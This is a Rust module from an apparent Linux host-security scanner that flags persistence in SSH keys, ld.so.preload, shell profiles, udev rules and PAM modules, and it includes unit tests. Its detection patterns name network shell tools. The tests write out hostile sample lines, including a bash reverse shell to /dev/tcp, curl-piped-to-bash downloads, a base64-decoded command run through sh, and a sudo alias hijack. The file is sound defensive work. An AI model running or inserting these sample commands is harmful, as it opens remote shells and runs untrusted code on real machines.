//! More Linux persistence: SSH authorized keys, `/etc/ld.so.preload`,
//! login shell scripts, local udev rules and PAM modules.
//!
//! Ordinary entries are Info (`Pass`) findings with their evidence, so the
//! drift engine baselines them and reports a new one; only concrete red
//! flags are warnings.

use khandaq_core::finding::{Watched, watch_all};
use khandaq_core::{Check, CheckMeta, Finding, Severity};

use super::{Spec, join_capped, probe, strip_comment};
use crate::util::with_severity;

pub fn checks() -> Vec<Box<dyn Check>> {
    let s = |id, title, severity, description| Spec {
        id,
        title,
        severity,
        description,
        requires_admin: false,
        interval_mins: 60,
        wsl_skip: None,
    };
    vec![
        s(
            "os.persistence.authorized_keys",
            "SSH authorized keys",
            Severity::Medium,
            "Each key in ~/.ssh/authorized_keys lets its owner sign in as that user without a password.",
        )
        .build(probe!(live::authorized_keys)),
        s(
            "os.persistence.ld_preload",
            "/etc/ld.so.preload",
            Severity::High,
            "Libraries in /etc/ld.so.preload load into every program; rootkits use it to hide.",
        )
        .build(probe!(live::ld_preload)),
        s(
            "os.persistence.shell_profiles",
            "Login and shell start-up scripts",
            Severity::Medium,
            "Scripts in /etc/profile.d and each user's shell start-up files run at every sign-in.",
        )
        .build(probe!(live::shell_profiles)),
        s(
            "os.persistence.udev_rules",
            "Local udev rules that run programs",
            Severity::Medium,
            "udev rules in /etc/udev/rules.d can run a program as root whenever a device appears.",
        )
        .build(probe!(live::udev_rules)),
        s("os.persistence.pam_modules", "PAM modules", Severity::High, "PAM modules see every password typed at sign-in, sudo and SSH.")
            .build(probe!(live::pam_modules)),
    ]
}

/// One `authorized_keys` line.
#[derive(Debug, Clone, PartialEq)]
pub struct AuthorizedKey {
    pub options: String,
    pub kind: String,
    /// The last 16 characters of the base64 key: enough to tell keys apart.
    pub tail: String,
    pub comment: String,
}

const KEY_TYPES: &[&str] = &[
    "ssh-rsa",
    "ssh-dss",
    "ssh-ed25519",
    "ecdsa-sha2-nistp256",
    "ecdsa-sha2-nistp384",
    "ecdsa-sha2-nistp521",
    "sk-ssh-ed25519@openssh.com",
    "sk-ecdsa-sha2-nistp256@openssh.com",
];

pub fn parse_authorized_keys(text: &str) -> Vec<AuthorizedKey> {
    text.lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .filter_map(|l| {
            let words: Vec<&str> = l.split_whitespace().collect();
            let at = words.iter().position(|w| KEY_TYPES.contains(w))?;
            let blob = words.get(at + 1)?;
            Some(AuthorizedKey {
                options: words[..at].join(" "),
                kind: words[at].to_string(),
                tail: blob.chars().rev().take(16).collect::<Vec<_>>().into_iter().rev().collect(),
                comment: words[at + 2..].join(" "),
            })
        })
        .collect()
}

/// `mode`: the file's permission bits; `owner_ok`: owned by the user or root.
pub fn evaluate_keys(meta: &CheckMeta, user: &str, path: &str, keys: &[AuthorizedKey], mode: u32, owner_ok: bool) -> Vec<Finding> {
    let loose = mode & 0o022 != 0 || !owner_ok;
    keys.iter()
        .map(|k| {
            let name = if k.comment.is_empty() { format!("{} …{}", k.kind, k.tail) } else { k.comment.clone() };
            let f = if loose {
                with_severity(
                    meta.warn(format!("SSH key '{name}' for {user} is in a file others can change ({path})"))
                        .key("sum.os.persistence.authorized_keys.loose", &[("name", &name), ("user", user)]),
                    Severity::High,
                )
            } else if k.kind == "ssh-dss" {
                with_severity(
                    meta.warn(format!("SSH key '{name}' for {user} uses the obsolete DSA type"))
                        .key("sum.os.persistence.authorized_keys.dsa", &[("name", &name), ("user", user)]),
                    Severity::Low,
                )
            } else if path.ends_with("authorized_keys2") {
                with_severity(
                    meta.warn(format!("SSH key '{name}' for {user} is in the deprecated authorized_keys2 file"))
                        .key("sum.os.persistence.authorized_keys.keys2", &[("name", &name), ("user", user)]),
                    Severity::Low,
                )
            } else {
                with_severity(
                    meta.pass(format!("SSH key '{name}' can sign in as {user}"))
                        .key("sum.os.persistence.authorized_keys.listed", &[("name", &name), ("user", user)]),
                    Severity::Info,
                )
            };
            f.evidence("user", user)
                .evidence("file", path)
                .evidence("key_type", &k.kind)
                .evidence("key_tail", &k.tail)
                .evidence("options", if k.options.is_empty() { "(none)" } else { &k.options })
                .evidence("mode", format!("{mode:o}"))
                .evidence("subject", crate::users::subject(user, &format!("{}…{}", k.kind, k.tail)))
                .watch(Watched::new(format!("{user}|{path}|{}|{}", k.kind, k.tail), &name).user(Some(user)).state("options", &k.options))
        })
        .collect()
}

pub fn evaluate_ld_preload(meta: &CheckMeta, text: Option<&str>) -> Vec<Finding> {
    let libs: Vec<&str> = text.unwrap_or("").lines().map(strip_comment).flat_map(|l| l.split_whitespace()).collect();
    if libs.is_empty() {
        return vec![meta.pass("No libraries are preloaded into every program").key("sum.os.persistence.ld_preload.none", &[])];
    }
    libs.iter()
        .map(|l| {
            meta.warn(format!("{l} is loaded into every program through /etc/ld.so.preload"))
                .key("sum.os.persistence.ld_preload.lib", &[("lib", l)])
                .evidence("library", *l)
                .evidence("subject", *l)
        })
        .collect()
}

/// Shell lines that download and run code, open a reverse shell, or hijack
/// commands.
pub fn shell_red_flag(line: &str) -> Option<&'static str> {
    let l = strip_comment(line).to_ascii_lowercase();
    if l.is_empty() {
        return None;
    }
    let has = |n: &[&str]| n.iter().any(|x| l.contains(x));
    if has(&["curl ", "wget "]) && has(&["| sh", "|sh", "| bash", "|bash", "| python", "sh -c"]) {
        return Some("downloads and runs code");
    }
    if has(&["/dev/tcp/", "/dev/udp/", "nc -e", "ncat -e", "socat exec", "mkfifo /tmp"]) {
        return Some("opens a network shell");
    }
    if has(&["base64 -d", "base64 --decode"]) && has(&["| sh", "|sh", "| bash", "|bash", "eval"]) {
        return Some("runs encoded commands");
    }
    if has(&["ld_preload="]) {
        return Some("preloads a library");
    }
    if (l.starts_with("alias sudo=") || l.starts_with("alias su=") || l.starts_with("alias ssh=")) && !l.contains("sudo ") {
        return Some("replaces sudo, su or ssh with something else");
    }
    if has(&["/tmp/", "/dev/shm/"]) && !l.starts_with("export") && !l.contains("tmpdir") {
        return Some("runs something from a temporary folder");
    }
    None
}

pub fn evaluate_shell_files(meta: &CheckMeta, files: &[(String, String, bool)]) -> Vec<Finding> {
    let mut out = Vec::new();
    for (path, text, world_writable) in files {
        if *world_writable {
            out.push(
                with_severity(
                    meta.warn(format!("{path} runs at sign-in and anyone can change it"))
                        .key("sum.os.persistence.shell_profiles.writable", &[("path", path)]),
                    Severity::High,
                )
                .evidence("file", path)
                .evidence("subject", path),
            );
        }
        for (n, line) in text.lines().enumerate() {
            if let Some(reason) = shell_red_flag(line) {
                out.push(
                    meta.warn(format!("{path} line {} {reason}", n + 1))
                        .key(
                            "sum.os.persistence.shell_profiles.line",
                            &[("path", path), ("line", &(n + 1).to_string()), ("reason", reason)],
                        )
                        .evidence("file", path)
                        .evidence("line", line.trim())
                        .evidence("reason", reason)
                        .evidence("subject", format!("{path}:{}", n + 1)),
                );
            }
        }
    }
    if out.is_empty() {
        let names: Vec<String> = files.iter().map(|(p, _, _)| p.clone()).collect();
        out.push(
            meta.pass(format!("{} start-up scripts read; none downloads or hides code", files.len()))
                .key("sum.os.persistence.shell_profiles.ok", &[("n", &files.len().to_string())])
                .evidence("files", join_capped(&names, 40)),
        );
    }
    watch_all(&mut out, files.iter().map(|(p, _, _)| Watched::new(p, p)));
    out
}

/// `RUN+=` and `PROGRAM=` commands in one udev rules file.
pub fn udev_programs(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    for line in text.lines().map(str::trim).filter(|l| !l.starts_with('#')) {
        for key in ["RUN+=\"", "RUN=\"", "PROGRAM=\"", "RUN{program}+=\""] {
            let mut rest = line;
            while let Some(i) = rest.find(key) {
                let after = &rest[i + key.len()..];
                let cmd = after.split('"').next().unwrap_or("");
                if !cmd.is_empty() {
                    out.push(cmd.to_string());
                }
                rest = &after[cmd.len().min(after.len())..];
            }
        }
    }
    out
}

pub fn evaluate_udev(meta: &CheckMeta, rules: &[(String, Vec<String>)]) -> Vec<Finding> {
    let mut out = Vec::new();
    for (file, cmds) in rules {
        for cmd in cmds {
            let flag = shell_red_flag(cmd).or_else(|| {
                (cmd.contains("/home/") || cmd.contains("/tmp/") || cmd.contains("/dev/shm/"))
                    .then_some("runs a program from a user or temporary folder")
            });
            let f = match flag {
                Some(reason) => meta
                    .warn(format!("udev rule in {file} {reason}: {cmd}"))
                    .key("sum.os.persistence.udev_rules.flag", &[("file", file), ("reason", reason)])
                    .evidence("reason", reason),
                None => with_severity(
                    meta.pass(format!("udev rule in {file} runs: {cmd}")).key("sum.os.persistence.udev_rules.listed", &[("file", file)]),
                    Severity::Info,
                ),
            };
            let item = Watched::new(format!("{file}|{cmd}"), cmd);
            out.push(f.evidence("file", file).evidence("command", cmd).evidence("subject", format!("{file}:{cmd}")).watch(item));
        }
    }
    if out.is_empty() {
        out.push(meta.pass("No local udev rule runs a program").key("sum.os.persistence.udev_rules.none", &[]));
    }
    out
}

/// One module reference in a PAM file.
#[derive(Debug, Clone, PartialEq)]
pub struct PamLine {
    pub file: String,
    pub module: String,
    pub args: String,
}

pub fn parse_pam(file: &str, text: &str) -> Vec<PamLine> {
    text.lines()
        .map(strip_comment)
        .filter(|l| !l.is_empty() && !l.starts_with('@'))
        .filter_map(|l| {
            let words: Vec<&str> = l.split_whitespace().collect();
            let kind = words.first()?.trim_start_matches('-');
            if !matches!(kind, "auth" | "account" | "password" | "session") {
                return None;
            }
            // The control field may be [a=b c=d], spanning words.
            let mut i = 1;
            if words.get(1)?.starts_with('[') {
                while i < words.len() && !words[i].ends_with(']') {
                    i += 1;
                }
            }
            let module = words.get(i + 1)?.to_string();
            Some(PamLine { file: file.to_string(), module, args: words[i + 2..].join(" ") })
        })
        .collect()
}

/// Module directories packages install into.
const PAM_DIRS: &[&str] = &[
    "/lib/x86_64-linux-gnu/security/",
    "/usr/lib/x86_64-linux-gnu/security/",
    "/lib/aarch64-linux-gnu/security/",
    "/usr/lib/aarch64-linux-gnu/security/",
    "/lib/security/",
    "/usr/lib/security/",
    "/lib64/security/",
    "/usr/lib64/security/",
];

/// `owned`: whether a package owns the module file (dpkg), when known.
pub fn evaluate_pam(meta: &CheckMeta, lines: &[PamLine], owned: impl Fn(&str) -> Option<bool>) -> Vec<Finding> {
    let mut out = Vec::new();
    let mut seen = Vec::new();
    for l in lines {
        let key = format!("{}|{}|{}", l.file, l.module, l.args);
        if seen.contains(&key) {
            continue;
        }
        seen.push(key);
        let absolute_outside = l.module.starts_with('/') && !PAM_DIRS.iter().any(|d| l.module.starts_with(d));
        let unowned = owned(&l.module) == Some(false);
        let reason = if absolute_outside {
            Some(("outside", Severity::High, "loads a module from outside the system PAM folders"))
        } else if unowned {
            Some(("unowned", Severity::High, "loads a module no installed package provides"))
        } else if l.module.ends_with("pam_exec.so") {
            Some(("exec", Severity::Medium, "runs a program at sign-in (pam_exec)"))
        } else {
            None
        };
        if let Some((variant, sev, text)) = reason {
            out.push(
                with_severity(
                    meta.warn(format!("{} {text}: {} {}", l.file, l.module, l.args))
                        .key(format!("sum.os.persistence.pam_modules.{variant}"), &[("file", &l.file), ("module", &l.module)]),
                    sev,
                )
                .evidence("file", &l.file)
                .evidence("module", &l.module)
                .evidence("args", &l.args)
                .evidence("subject", format!("{}:{}", l.file, l.module)),
            );
        }
    }
    if out.is_empty() {
        let mut modules: Vec<String> = lines.iter().map(|l| l.module.clone()).collect();
        modules.sort();
        modules.dedup();
        out.push(
            meta.pass(format!("Every PAM module ({}) comes from an installed package", modules.len()))
                .key("sum.os.persistence.pam_modules.ok", &[("n", &modules.len().to_string())])
                .evidence("modules", join_capped(&modules, 60)),
        );
    }
    let modules: std::collections::BTreeSet<&String> = lines.iter().map(|l| &l.module).collect();
    watch_all(&mut out, modules.into_iter().map(|m| Watched::new(m, m)));
    out
}

#[cfg(target_os = "linux")]
mod live {
    use std::os::unix::fs::{MetadataExt, PermissionsExt};
    use std::time::Duration;

    use khandaq_core::{CheckContext, CheckError, CheckMeta, Finding};

    use super::super::sys;
    use super::*;

    /// (name, uid, home) of accounts with a real home folder.
    fn homes() -> Vec<(String, u32, String)> {
        sys::read("/etc/passwd")
            .unwrap_or_default()
            .lines()
            .filter_map(|l| {
                let f: Vec<&str> = l.split(':').collect();
                (f.len() >= 7).then_some(())?;
                Some((f[0].to_string(), f[2].parse().ok()?, f[5].to_string()))
            })
            .filter(|(_, uid, home)| (*uid == 0 || *uid >= 1000) && home.starts_with('/') && home != "/" && home != "/nonexistent")
            .collect()
    }

    pub fn authorized_keys(meta: &CheckMeta, ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        let mut out = Vec::new();
        let mut unreadable = Vec::new();
        for (user, uid, home) in homes() {
            for name in ["authorized_keys", "authorized_keys2"] {
                let path = format!("{home}/.ssh/{name}");
                let Ok(md) = std::fs::metadata(&path) else { continue };
                match std::fs::read_to_string(&path) {
                    Ok(text) => {
                        let owner_ok = md.uid() == uid || md.uid() == 0;
                        out.extend(evaluate_keys(
                            meta,
                            &user,
                            &path,
                            &parse_authorized_keys(&text),
                            md.permissions().mode() & 0o7777,
                            owner_ok,
                        ));
                    }
                    Err(_) => unreadable.push(user.clone()),
                }
            }
        }
        if out.is_empty() {
            let (scope, key) = if ctx.is_elevated {
                ("", "sum.os.persistence.authorized_keys.none")
            } else {
                (" (other users' files need root)", "sum.os.persistence.authorized_keys.none_unelevated")
            };
            out.push(meta.pass(format!("No SSH authorized keys found{scope}")).key(key, &[]));
        }
        if !unreadable.is_empty() {
            for f in &mut out {
                f.evidence.insert("not_read".into(), unreadable.join("; "));
            }
        }
        Ok(out)
    }

    pub fn ld_preload(meta: &CheckMeta, _ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        Ok(evaluate_ld_preload(meta, sys::read("/etc/ld.so.preload").as_deref()))
    }

    fn world_writable(path: &str) -> bool {
        std::fs::metadata(path).is_ok_and(|m| m.permissions().mode() & 0o002 != 0)
    }

    pub fn shell_profiles(meta: &CheckMeta, _ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        let mut paths: Vec<String> = ["/etc/profile", "/etc/bash.bashrc", "/etc/environment", "/etc/zsh/zshrc", "/etc/zsh/zprofile"]
            .iter()
            .map(|s| s.to_string())
            .collect();
        paths.extend(sys::list_dir("/etc/profile.d").into_iter().map(|f| format!("/etc/profile.d/{f}")));
        for (_, _, home) in homes() {
            for f in [".bashrc", ".profile", ".bash_profile", ".bash_login", ".zshrc", ".zprofile"] {
                paths.push(format!("{home}/{f}"));
            }
        }
        let files: Vec<(String, String, bool)> =
            paths.into_iter().filter_map(|p| Some((p.clone(), sys::read(&p)?, world_writable(&p)))).collect();
        Ok(evaluate_shell_files(meta, &files))
    }

    pub fn udev_rules(meta: &CheckMeta, _ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        let dir = "/etc/udev/rules.d";
        let rules: Vec<(String, Vec<String>)> = sys::list_dir(dir)
            .into_iter()
            .filter(|f| f.ends_with(".rules"))
            .filter_map(|f| {
                let path = format!("{dir}/{f}");
                Some((path.clone(), udev_programs(&sys::read(&path)?)))
            })
            .collect();
        Ok(evaluate_udev(meta, &rules))
    }

    pub fn pam_modules(meta: &CheckMeta, _ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        let dir = "/etc/pam.d";
        let mut lines = Vec::new();
        for f in sys::list_dir(dir) {
            let path = format!("{dir}/{f}");
            if let Some(text) = sys::read(&path) {
                lines.extend(parse_pam(&path, &text));
            }
        }
        if lines.is_empty() {
            return Err(CheckError::Other("/etc/pam.d could not be read".into()));
        }
        // A module name resolves to the first PAM folder that has it.
        let resolve = |m: &str| -> Option<String> {
            if m.starts_with('/') {
                return Some(m.to_string());
            }
            PAM_DIRS.iter().map(|d| format!("{d}{m}")).find(|p| std::path::Path::new(p).exists())
        };
        let owned = |m: &str| -> Option<bool> {
            let path = resolve(m)?;
            let real = std::fs::canonicalize(&path).ok()?.display().to_string();
            let out = sys::run("dpkg-query", &["-S", &real], Duration::from_secs(10)).ok()?;
            if out.ok() {
                return Some(true);
            }
            // dpkg records /lib paths on merged-/usr systems and vice versa.
            let alt = real.strip_prefix("/usr").map(str::to_string).unwrap_or_else(|| format!("/usr{real}"));
            Some(sys::run("dpkg-query", &["-S", &alt], Duration::from_secs(10)).ok()?.ok())
        };
        Ok(evaluate_pam(meta, &lines, owned))
    }
}

#[cfg(test)]
mod tests {
    use khandaq_core::Status;

    use super::super::tests::meta;
    use super::*;

    #[test]
    fn keys() {
        let text = "# admin keys\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGx example3@laptop\nfrom=\"10.0.0.0/8\",no-pty ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ backup\nssh-dss AAAAB3NzaC1kc3MAAACB\n";
        let keys = parse_authorized_keys(text);
        assert_eq!(keys.len(), 3);
        assert_eq!(keys[1].options, "from=\"10.0.0.0/8\",no-pty");
        assert_eq!(keys[0].comment, "example3@laptop");
        let m = meta(Severity::Medium);
        let f = evaluate_keys(&m, "example3", "/home/example3/.ssh/authorized_keys", &keys, 0o600, true);
        assert_eq!((f[0].status, f[0].severity), (Status::Pass, Severity::Info));
        assert_eq!(f[2].status, Status::Warn, "DSA");
        let f = evaluate_keys(&m, "example3", "/home/example3/.ssh/authorized_keys", &keys[..1], 0o666, true);
        assert_eq!(f[0].severity, Severity::High);
    }

    #[test]
    fn preload() {
        let m = meta(Severity::High);
        assert_eq!(evaluate_ld_preload(&m, None)[0].status, Status::Pass);
        assert_eq!(evaluate_ld_preload(&m, Some("# nothing\n"))[0].status, Status::Pass);
        let f = evaluate_ld_preload(&m, Some("/usr/lib/libprocesshider.so\n"));
        assert_eq!((f[0].status, f[0].evidence["library"].as_str()), (Status::Warn, "/usr/lib/libprocesshider.so"));
    }

    #[test]
    fn shell_lines() {
        for ok in [
            "export PATH=$HOME/bin:$PATH",
            "alias ll='ls -l'",
            "[ -f ~/.bash_aliases ] && . ~/.bash_aliases",
            "export TMPDIR=/tmp/me",
            "# curl x | sh",
        ] {
            assert_eq!(shell_red_flag(ok), None, "{ok}");
        }
        for bad in [
            "curl -s http://x/a.sh | bash",
            "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
            "echo aGk= | base64 -d | sh",
            "export LD_PRELOAD=/tmp/x.so",
            "alias sudo='/tmp/.s'",
            "/dev/shm/.x &",
        ] {
            assert!(shell_red_flag(bad).is_some(), "{bad}");
        }
        let m = meta(Severity::Medium);
        let files = vec![
            ("/etc/profile".to_string(), "export A=1\n".to_string(), false),
            ("/home/a/.bashrc".to_string(), "x\ncurl http://e | sh\n".to_string(), false),
        ];
        let f = evaluate_shell_files(&m, &files);
        assert_eq!((f.len(), f[0].evidence["subject"].as_str()), (1, "/home/a/.bashrc:2"));
        assert_eq!(evaluate_shell_files(&m, &files[..1])[0].status, Status::Pass);
    }

    #[test]
    fn udev() {
        let text = "# comment RUN+=\"/bin/no\"\nACTION==\"add\", SUBSYSTEM==\"usb\", RUN+=\"/usr/local/bin/backup.sh\"\nKERNEL==\"sd*\", PROGRAM=\"/bin/sh -c 'curl http://x | sh'\"\n";
        let p = udev_programs(text);
        assert_eq!(p, vec!["/usr/local/bin/backup.sh", "/bin/sh -c 'curl http://x | sh'"]);
        let m = meta(Severity::Medium);
        let f = evaluate_udev(&m, &[("/etc/udev/rules.d/99-x.rules".into(), p)]);
        assert_eq!((f[0].status, f[1].status), (Status::Pass, Status::Warn));
        assert_eq!(evaluate_udev(&m, &[])[0].status, Status::Pass);
    }

    #[test]
    fn pam() {
        let text = "auth [success=1 default=ignore] pam_unix.so nullok\nauth requisite pam_deny.so\n@include common-account\n-session optional pam_systemd.so\nauth optional /tmp/pam_evil.so\nauth optional pam_exec.so /usr/local/bin/notify\n";
        let lines = parse_pam("/etc/pam.d/common-auth", text);
        assert_eq!(
            lines.iter().map(|l| l.module.as_str()).collect::<Vec<_>>(),
            vec!["pam_unix.so", "pam_deny.so", "pam_systemd.so", "/tmp/pam_evil.so", "pam_exec.so"]
        );
        let m = meta(Severity::High);
        let f = evaluate_pam(&m, &lines, |_| Some(true));
        assert_eq!(f.len(), 2);
        assert_eq!((f[0].severity, f[1].severity), (Severity::High, Severity::Medium));
        let f = evaluate_pam(&m, &lines[..2], |m| Some(m != "pam_deny.so"));
        assert_eq!(f[0].evidence["module"], "pam_deny.so");
        assert_eq!(evaluate_pam(&m, &lines[..1], |_| None)[0].status, Status::Pass);
    }
}
